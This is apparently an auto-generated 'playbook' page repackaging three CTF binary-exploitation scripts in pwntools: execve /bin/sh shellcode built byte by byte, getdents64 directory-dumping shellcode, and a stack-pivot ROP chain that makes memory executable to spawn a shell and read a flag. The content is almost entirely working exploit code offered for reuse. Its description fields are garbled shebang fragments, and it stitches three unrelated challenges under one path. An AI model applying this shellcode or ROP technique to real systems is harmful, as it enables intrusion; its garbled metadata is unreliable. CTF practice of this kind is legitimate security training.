# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7146B3B5B90774A5`
> Repository: nobodyisnobody/write-ups
> Original path: MetaCtf.2021/pwn/Twos.Compliment/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/MetaCtf.2021/pwn/Twos.Compliment/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** MetaCtf.2021
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- simple shellcode that does getdents64 and write output

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- simple shellcode that does getdents64 and write output

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python

## Tools

python, pwntools, netcat, gdb

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shellcode that will be generated

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF('./two')

host, port = "host1.metaproblems.com", "5480"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

# shellcode that will be generated 
shellc2 = asm('''
        xor esi, esi
        push rsi
        mov rbx, 0x68732f2f6e69622f
        push rbx
        push rsp
        pop rdi
        imul esi
        mov al, 0x3b
        syscall
  ''')

# generate shellcode source that generate shellc2 write it to rdi at beginning
shellcode = 'begin:\n'
for c in shellc2:
  b = ord(c) & 1
  shellcode += 'mov al,'+str(ord(c)&0xfe)+'\n'
  if (b):
    shellcode += 'inc al\n'
  shellcode += 'stosb\n'
shellcode += 'loop begin\n'

shellc = asm(shellcode)
print(hexdump(shellc))

p.sendafter('shellcode?\n', shellc)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- simple shellcode that does getdents64 and write output

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF('./chall')

host, port = "{target_ip}", "1337"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

# simple shellcode that does getdents64 and write output
shellc = asm('''
  push 3
  pop rdi
  mov edx,0x1000
  mov rsi,rsp
  sub rsi,rdx
  push 0xd9
  pop rax
  syscall

  push 1
  pop rdi
  mov edx,eax
  push 1
  pop rax
  syscall

  push 60
  pop rax
  syscall
''')

p.send(shellc)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- execve shellcode

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.terminal = ['xfce4-terminal', '--title=GDB-Pwn', '--zoom=0', '--geometry=128x98+2900+0', '-e']
context.log_level = 'info'

exe = ELF("./skilltest_patched")
libc = ELF("./libc-2.34.so")

host, port = "skilltest.nc.jctf.pro", "1337"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

# execve shellcode
shellc = asm('''
	xor esi, esi
	push rsi
	mov rbx, 0x68732f2f6e69622f
	push rbx
	push rsp
	pop rdi
	imul esi
	mov al, 0x3b
	syscall
  ''')

pivot = 0x0000000000401348 # leave ; ret
pop_rbp = 0x00000000004012bd # pop rbp ; ret
pop_rdi_leave = 0x00000000004018dc # pop rdi ; nop ; leave ; ret
add_gadget = 0x00000000004012bc # add dword ptr [rbp - 0x3d], ebx ; nop ; ret
set_edx = 0x0000000000401802 # mov edx, dword ptr [rbp - 0x10] ; cmp rax, rdx ; ja 0x401798 ; nop ; nop ; leave ; ret
set_rax = 0x00000000004013e9 # mov rax, qword ptr [rbp - 0x18] ; leave ; ret
add_esi = 0x00000000004013e5 # add esi, eax ; add byte ptr [rax], al ; mov rax, qword ptr [rbp - 0x18] ; leave ; ret

payload = 'A'*0x28 + p64(0x03fe000)+p64(0)*2+p64(0x03fe000)+p64(pivot)
p.sendafter('Nick: ', payload)

# change 0x03fe000 zone mprotect to rwx, then jump to our shellcode
payload2 = p64(0x03fe028)+p64(set_rax)+p64(0x03fe000)+p64(0)*2+p64(0x03fe030)+p64(0x40133a)+p64(0x03fe040)+shellc

p.sendafter('Clan tag: ', payload2)

p.sendline('cat /flag.txt')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `MetaCtf.2021/pwn/Twos.Compliment/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/MetaCtf.2021/pwn/Twos.Compliment/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/NiteCTF.2022/pwn/dented-shell/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/justCTF.2022/pwn/skilltest/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
